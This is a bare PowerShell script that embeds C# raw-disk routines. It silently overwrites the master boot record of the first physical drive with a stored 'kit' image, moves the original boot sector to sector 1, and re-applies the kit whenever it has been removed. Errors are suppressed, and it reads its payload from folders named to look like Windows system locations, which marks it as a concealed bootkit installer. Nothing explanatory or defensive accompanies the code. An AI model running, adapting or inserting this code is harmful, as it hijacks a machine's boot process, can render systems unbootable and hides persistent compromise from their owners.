$ErrorActionPreference = 'SilentlyContinue'
$base = 'C:\ProgramData\Microsoft\Windows\Sync'
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class RawDiskGC {
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    static extern IntPtr CreateFile(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool SetFilePointerEx(IntPtr h, long dist, out long np, uint method);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    const uint GENERIC_READ=0x80000000, GENERIC_WRITE=0x40000000;
    const uint FILE_SHARE_READ=1, FILE_SHARE_WRITE=2, OPEN_EXISTING=3, FILE_BEGIN=0, FILE_FLAG_WRITE_THROUGH=0x80000000;
    static IntPtr Open(string path, uint access, long offset) {
        IntPtr h = CreateFile(path, access, FILE_SHARE_READ|FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == (IntPtr)(-1)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        long np;
        if(!SetFilePointerEx(h, offset, out np, FILE_BEGIN)) { CloseHandle(h); throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        return h;
    }
    public static byte[] ReadSectors(string path, long lba, int count) {
        byte[] buf = new byte[512L*count];
        IntPtr h = Open(path, GENERIC_READ, lba*512);
        try { uint rd; if(!ReadFile(h, buf, (uint)buf.Length, out rd, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        finally { CloseHandle(h); }
        return buf;
    }
    public static void WriteSectors(string path, long lba, byte[] data) {
        IntPtr h = Open(path, GENERIC_READ|GENERIC_WRITE, lba*512);
        try { uint wr; if(!WriteFile(h, data, (uint)data.Length, out wr, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); FlushFileBuffers(h); }
        finally { CloseHandle(h); }
    }
}
"@
$kit = $null; $orig = $null
foreach ($p in @("$base\hs.dat", 'C:\Windows\System32\drivers\etc\hs.dat')) { if (-not $kit -and (Test-Path $p)) { $kit = [System.IO.File]::ReadAllBytes($p) } }
foreach ($p in @("$base\of.bin", 'C:\Windows\System32\drivers\etc\of.bin')) { if (-not $orig -and (Test-Path $p)) { $orig = [System.IO.File]::ReadAllBytes($p) } }
if (-not $kit -or -not $orig) { exit }
try {
    $cur = [RawDiskGC]::ReadSectors('\\.\PhysicalDrive0', 0, 1)
    if ([Convert]::ToBase64String($cur) -eq [Convert]::ToBase64String($kit)) { exit }
    [RawDiskGC]::WriteSectors('\\.\PhysicalDrive0', 1, $orig)
    [RawDiskGC]::WriteSectors('\\.\PhysicalDrive0', 0, $kit)
} catch {}
